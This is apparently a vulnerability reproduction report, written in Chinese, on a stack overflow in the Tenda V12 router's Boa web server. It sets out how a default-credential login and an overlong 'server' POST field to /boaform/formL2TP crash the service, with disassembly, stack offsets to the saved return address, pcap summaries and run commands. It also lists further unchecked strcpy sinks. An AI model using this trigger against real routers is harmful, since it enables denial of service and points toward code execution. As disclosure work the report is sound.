# VULN-v12-bof-forml2tp —— Tenda V12 V56.1.1.11 `/boaform/formL2TP` `server` 参数栈溢出（Boa 崩溃）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；
  MIPS32 大端 / uClibc 0.9.33；镜像 digest `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 发现来源：本轮用户要求深挖超危/高危漏洞（内存破坏线，人工静态 + 动态挖掘）；本轮不是单 CVE 种子
  流程，未做 NVD 扩展。
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，**未改动**）的 `formL2TP`（boa `0x43bce4`，
  URL `/boaform/formL2TP`）
- 触发：管理员登录（默认 `admin`/`admin`）后，向 `/boaform/formL2TP` 发
  `application/x-www-form-urlencoded` POST，字段 `addL2TP=1`（进入 add 分支，见 §5.2）
  加 `server=<≥468 字节的串>`
- 可观察现象（对照 → 触发）：
  - 对照 1：`server=1.2.3.4`（7 字节）→ `HTTP/1.0 200 OK`（空 body），随后 `GET /admin/login.asp`
    → 200，Boa 存活
  - 对照 2：`server=467` 字节（比 saved `$fp` 差 1 字节）→ `HTTP/1.0 200 OK`，Boa 存活
  - 触发：`server=468` 字节 → **请求没有任何响应字节，TCP 连接被对端关闭**；随后
    3 次 `GET /admin/login.asp` 全部连接失败（Boa 进程已死）
- 证据（本目录）：
  - `evidence/VULN-v12-bof-forml2tp.pcap` —— 103 帧真实抓包（32,056 字节，sha256 见
    `evidence/SHA256SUMS`）
  - `poc/vuln-v12-bof-forml2tp.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 含静态反汇编、pcap 逐帧摘要、实测阈值与边界

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80（Boa 的 `/boaform/` 接口）。
- 需要管理员会话：`boa.conf` 配了 `Auth /boaform/admin /var/boaUser.passwd`，
  未登录的 `POST /boaform/formL2TP` 被 Boa 网关 302 到 `/admin/login.asp`，handler 不执行。
  登录 `POST /boaform/admin/formLogin`（`save=Login&username=admin&password=admin`）→ `301
  easySet.html`；Boa 按**源 IP** 记住授权，不设 cookie。
- 需要 `addL2TP` 字段非空：`formL2TP` 先看 `lst`（0x43bd30，列表动作）、再看 `l2tpen`
  （0x43bd6c，`=1` 使能动作，命中即 `b 0x43ca94` 结束），最后看 `addL2TP`
  （0x43bdfc，结果存 `fp+0x2c`；0x43bebc `lb $t8,($t8); beqz $t8, 0x43c678`）。只有 `addL2TP`
  非空才走到 `server` 的 `strcpy`。**不需要**其它字段（其余 keep、tunnel_secret 等缺省为空串）。
- 默认凭据：`/etc/config_default.xml` 的 `SUSER_NAME=admin`、`SUSER_PASSWORD=admin`
  （本镜像 entry 把它们写进 MIB）。
- 证据强度边界（如实）：
  - 本报告证明的是**内存破坏 → 进程崩溃（DoS）**：`server` 长度 468 时，`strcpy` 写入的
    NUL 正好落在 saved `$fp`（`fp+0x578`），函数 `lw $fp, 0x578($sp)` 恢复出被破坏的帧指针，
    返回后进程崩溃。
  - **未**构造可控 `$ra`（saved `$ra` 在 `fp+0x57c`，距目的缓冲区 472 字节；要写到它需要
    `server` ≥ 472 字节，本轮只做到「写坏 saved `$fp` 即崩溃」，没有做 ROP/可控跳转验证）。
    因此不声称 RCE 或控制流劫持。
  - 崩溃后容器**不会**自动拉起 Boa（见 §3 差异 3），同一个容器复跑需 `docker restart`。

## 3. 复现环境

- 镜像：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像名按脱敏约定不写前缀，`docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56.1.1.11$'`
  自发现）。
- 启动：`docker run -itdP --name <name> <image>`（`-P` 每次分配不同宿主端口，
  `docker port <name> 80/tcp` 现查；容器无提权参数）。就绪约 1–2 秒（`HEALTHCHECK` 打
  `/admin/login.asp`，要求 200 且含 `formLogin`）。
- 与真实设备的差异（均为仿真垫片，厂商 `boa` 原样未改；详见仓库 README）：
  1. 厂商 MIPS32 二进制经 `qemu-mips-static` + `chroot /v12root` 运行。
  2. `/bin/configd` 打了 `mib_init()` 强制成功的补丁，MIB 只有 entry 播种的
     `SUSER_NAME`/`SUSER_PASSWORD` 等少数项（本漏洞不依赖 MIB，实测两端都可触发）。
  3. **崩溃后 Boa 不会被 entry.sh 的 supervisor 拉起**：entry.sh 的循环判活是
     `/busybox ps | /busybox grep -q 'qemu-mips-static /bin/boa'`，`ps` 输出里必然包含
     `grep` 自身命令行（含该字符串），`grep -q` 恒为 0，所以判活永远认为 Boa 还在。
     结果是：触发崩溃的容器里 Boa 一直死着，**复跑（包括 `repro-verify.sh` 再跑一遍 PoC）
     前必须 `docker restart`**。容器本身显示 healthy 只是 healthcheck 还没转 unhealthy。
     这是本实验镜像的运维差异，不是目标固件行为（真实设备有看门狗/rc 重启）。
  4. `docker restart` 之后 `-P` 的宿主端口**可能变化**，重启后必须重新
     `docker port <name> 80/tcp` 取端口。

## 4. 复现步骤（可重跑）

```bash
# 0) 镜像自发现 + 起新容器（每次触发崩溃后重来都从这步起）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker run -itdP --name v12lab "$IMG"
PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 返回 200（约 1–2 秒）

# 1) 单独跑 PoC（会自带对照 + 触发；末尾会登出态无需清理）
REPRO_NONCE=RV-local-0000000000000001 \
  python3 poc/vuln-v12-bof-forml2tp.py --target "http://127.0.0.1:$PORT"

# 2) 抓包 + 跑 PoC + 归档 + 回写 MANIFEST（macOS 无 /proc，用手工抓包路径）
KIT=/path/to/vul/kit
export PATH=/path/to/build/work/bin:$PATH     # Darwin 没有 timeout(1)，需要 GNOME timeout 垫片
bash "$KIT/scripts/capture-pcap.sh" start VULN-v12-bof-forml2tp \
     --port "$PORT" --iface lo0 --max-secs 12
#   记下 STARTED 行的 nonce
NONCE=RV-xxxxxxxxxxxxxxxxxxxxxxxx
REPRO_NONCE=$NONCE python3 poc/vuln-v12-bof-forml2tp.py --target "http://127.0.0.1:$PORT"
#   等 dumpcap 按 --max-secs 自己退出（pid 在 ~/.cache/vuln-repro-capture/<tag>/dumpcap.pid）
bash "$KIT/scripts/capture-pcap.sh" stop VULN-v12-bof-forml2tp --summary
python3 <coord>/withlock.py bash "$KIT/scripts/capture-pcap.sh" archive \
     VULN-v12-bof-forml2tp evidence/VULN-v12-bof-forml2tp.pcap
bash "$KIT/scripts/capture-pcap.sh" discard VULN-v12-bof-forml2tp

# 3) 重启容器（上一轮 PoC 已经把 Boa 打崩）、取新端口，再用同一 nonce 复核并回写 MANIFEST
docker restart v12lab ; PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 200
python3 <coord>/withlock.py bash "$KIT/scripts/repro-verify.sh" \
     poc/vuln-v12-bof-forml2tp.py --target "http://127.0.0.1:$PORT" \
     --cve VULN-v12-bof-forml2tp --nonce "$NONCE" --update-manifest
```

（Linux 上可用 `repro-verify.sh ... --capture-port "$PORT" --update-manifest` 一体化抓包；
本机是 macOS，抓包状态靠 dumpcap 的 `-a duration:12` 自己 flush。）

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-v12-bof-forml2tp.pcap`，103 帧，32,056 字节，sha256
  `828c1c0c394892815ab7e9b32426fb51d7c546f845d50c3e49ab164c37b7116e`
- 抓包参数（`evidence/MAP.tsv`）：iface `lo0`，filter `tcp port 56857`，
  2026-12-19T04:48:23Z → 2026-12-19T04:48:41Z，tag `VULN-v12-bof-forml2tp`
- 本次运行 nonce：`RV-9d6d684151870e35b6ee7b64`（`MANIFEST.json` 的 `nonce` 字段）。每个
  HTTP 请求都带 `X-Repro-Nonce` 头；PCAP 原始字节里在 10 帧出现（帧 5,17,29,41,53,65,77,87,94,101）：
  `tshark -r evidence/VULN-v12-bof-forml2tp.pcap -Y 'tcp contains "RV-9d6d684151870e35b6ee7b64"' -T fields -e frame.number`

逐帧摘要（`tshark -r ... -Y http -T fields -e frame.number -e http.request.method -e http.request.uri -e http.response.code -e http.content_length`）：

| 帧 | 请求 | 响应帧 | 响应 | 说明 |
|---|---|---|---|---|
| 5 | `GET /admin/login.asp` | 9 | `200` | 基线：Boa 在线 |
| 17 | `POST /boaform/admin/formLogin`（CL 97） | 21 | `301 → /easySet.html` | 登录 admin/admin |
| 29 | `POST /boaform/formL2TP`（CL 24，`addL2TP=1&server=1.2.3.4`） | 33 | `200`（CL 0） | 对照 1：7 字节，正常返回 |
| 41 | `GET /admin/login.asp` | 45 | `200` | 对照 1：Boa 存活 |
| 53 | `POST /boaform/formL2TP`（CL 484，`server` 467 字节） | 57 | `200`（CL 0） | 对照 2：差 1 字节到 saved `$fp` |
| 65 | `GET /admin/login.asp` | 69 | `200` | 对照 2：Boa 存活 |
| 77 | `POST /boaform/formL2TP`（CL 485，`server` 468 字节） | — | **无响应** | 触发：NUL 落在 saved `$fp`@`fp+0x578` |
| 87 / 94 / 101 | `GET /admin/login.asp` ×3 | — | **无响应** | 触发后 Boa 已死（3 次连接失败） |

### 5.2 静态（厂商 `boa` 未改，反汇编）

`formL2TP` @ `0x43bce4`（`work/rootfs/bin/boa`，MIPS32 大端）：

```
0x43bcf0  addiu $sp, $sp, -0x580        ; frame = 0x580
0x43bcf4  sw    $ra, 0x57c($sp)         ; saved $ra
0x43bcf8  sw    $fp, 0x578($sp)         ; saved $fp
...
0x43bdfc  jalr  boaGetVar(req, "addL2TP", "")   ; 结果 sw 到 0x2c($fp)
0x43bec0  lb    $t8, ($t8)
0x43bec4  beqz  $t8, 0x43c678           ; addL2TP 为空 -> 不走 add 分支
...
0x43bee8  jalr  boaGetVar(req, "server", "")    ; 结果 sw 到 0x28($fp)
0x43bef8  addiu $t8, $fp, 0x39c
0x43befc  addiu $t8, $t8, 8             ; dest = fp+0x3a4
0x43bf04  lw    $a1, 0x28($fp)          ; src  = server 的值
0x43bf08  lw    $t8, -0x6efc($gp)       ; GOT[strcpy] = 0x4cf420
0x43bf10  jalr  $t9                     ; strcpy(fp+0x3a4, server)  ← 无长度检查
```

- 目的缓冲区：`$fp+0x3a4`；帧 `0x580`，saved `$fp` 在 `$fp+0x578`（距目的 0x1d4 = 468 字节），
  saved `$ra` 在 `$fp+0x57c`（距目的 0x1d8 = 472 字节）。
- 阈值实测与偏移完全吻合：`server` 长度 L 写入 `0x3a4..0x3a4+L`（末尾 NUL 在 `0x3a4+L`）。
  L=467 → NUL 在 `0x577`，不碰 saved `$fp` → 存活；
  L=468 → NUL 在 `0x578`（saved `$fp` 的最高字节）→ 返回时 `lw $fp` 得到被破坏的帧指针 → 崩。
- 同函数内还有 3 处同样无长度检查的 `strcpy`：`tunnel_secret`→`fp+0x41d`（0x43c0ac）、
  `username`→`fp+0x43e`（0x43c194）、`password`→`fp+0x45d`（0x43c1e4）。本 PoC 只用了 `server`
  （最短到达崩溃的路径），其余三处同根因，未单独写 PoC（见 §7）。

### 5.3 关键响应 / 观测

- 触发帧 77 的 HTTP 请求头包含 `X-Repro-Nonce: RV-9d6d684151870e35b6ee7b64`，
  请求体 `addL2TP=1&server=` 后接 468 个 `A`（URL 编码后长度 485）。
- 触发后 TCP 连接被对端关闭且**没有任何响应字节**（PoC 输出 `status=None raw=0`），
  随后 3 次 `GET /admin/login.asp` 全部连接失败（容器内 `ps` 可见 `qemu-mips-static /bin/boa`
  进程消失 —— 这是运维观测，不属于 PoC 证据）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | `GET /admin/login.asp` | 200 | 200（帧 5/9） |
| 登录 | `POST /boaform/admin/formLogin`（admin/admin） | 301 | 301 → `/easySet.html`（帧 17/21） |
| 对照 1 | `addL2TP=1&server=1.2.3.4`（7 字节） | 200，存活 | 200（CL 0），`GET /admin/login.asp` 200（帧 29-45） |
| 对照 2 | `addL2TP=1&server=`467 字节 | 200，存活 | 200（CL 0），200（帧 53-69） |
| 触发 | `addL2TP=1&server=`468 字节 | 崩溃 | 无响应、连接关闭；3 次存活探测全失败（帧 77-101） |

判定：`poc/vuln-v12-bof-forml2tp.py` 的 6 条 `[PASS]` 全部成立，退出码 0；
`repro-verify.sh` 复核 PCAP 含本次 nonce、sha/帧数与 `SHA256SUMS` 一致 → `REPRO_VERIFY: PASS`。

## 7. 没测 / 未成功的部分（如实边界）

- **只证明到「栈溢出 → Boa 崩溃（DoS）」**；没有构造可控 `$ra` / ROP / 可控跳转，因此
  **不声称 RCE**。saved `$ra` 距缓冲区 472 字节，长度 ≥472 时会把 `$ra` 写成攻击者字节
  （`0x41414141` 之类），但那只是崩溃地址可控，能否变成代码执行未验证。
- 未在物理设备上验证；未验证 WAN 侧可达性；未验证其它固件版本/型号。
- 同函数另外 3 个同根因 sink（`tunnel_secret`/`username`/`password`）没有单独做 PoC，
  只做了静态定位。
- 本轮还静态定位了另外几个 handler 里的同类无界 `strcpy`（`formIPsec` 的 `remoteip`/
  `esp_ekey`/`esp_akey`/`ah_key`、`formSetVPN` 的 `server`/`userName`/`password`、
  `formSetLanIpv6` 的 `DNS1`/`DNS2`、`formWlSiteSurvey` 的 `key0`/`pskValue`、`formWlanSetup`
  的 `ssid`、`formWlWds` 的 `comment`）。其中：
  - `formWlWds` 的 `comment` 有 `strlen < 60` 的检查（`0x4625ac sltiu $t8,$t8,0x3c`），不可溢出；
  - `formIPsec`（`saveConf=1` 时）、`formSetVPN`（`mib_get(0xdc)` 失败）、
    `formSetLanIpv6`（`mib_set(0x13b)` 失败）在本镜像的 MIB 环境下走不到/提前返回
    （本镜像被补丁的 configd 没有装载 `config_default.xml` 的全量 MIB 表）——本轮**没有**
    在这些 handler 上做出可复现的溢出，属未完成项；
  - `formWlSiteSurvey` 依赖 Wi-Fi 扫描结果（`wlan_getEntry`/全局结果指针）才能走到
    `key0` 的 `strcpy`，本容器无无线数据，未验证。
- 本镜像 entry.sh 的 Boa 看门狗因 grep 自匹配失效（§3 差异 3），崩溃后需要人工
  `docker restart` 才能复跑；`repro-verify.sh` 复核时用的就是重启后的新容器与新端口。
- 没有发现提示注入或可疑指令型内容（固件字符串与响应体均当作数据）。

## 8. 参考

- 厂商固件：`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`
- 反汇编：`work/rootfs/bin/boa`（Boa/0.93.15，sha256
  `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`），`formL2TP` @ `0x43bce4`
- 同固件公开报告（仅作线索，**本报告结论以本机实测为准**）：
  `report-3.md` 提到的是 `formWlanSetup` 的 `ssid` 溢出，与本条（`formL2TP`）不是同一个 handler。
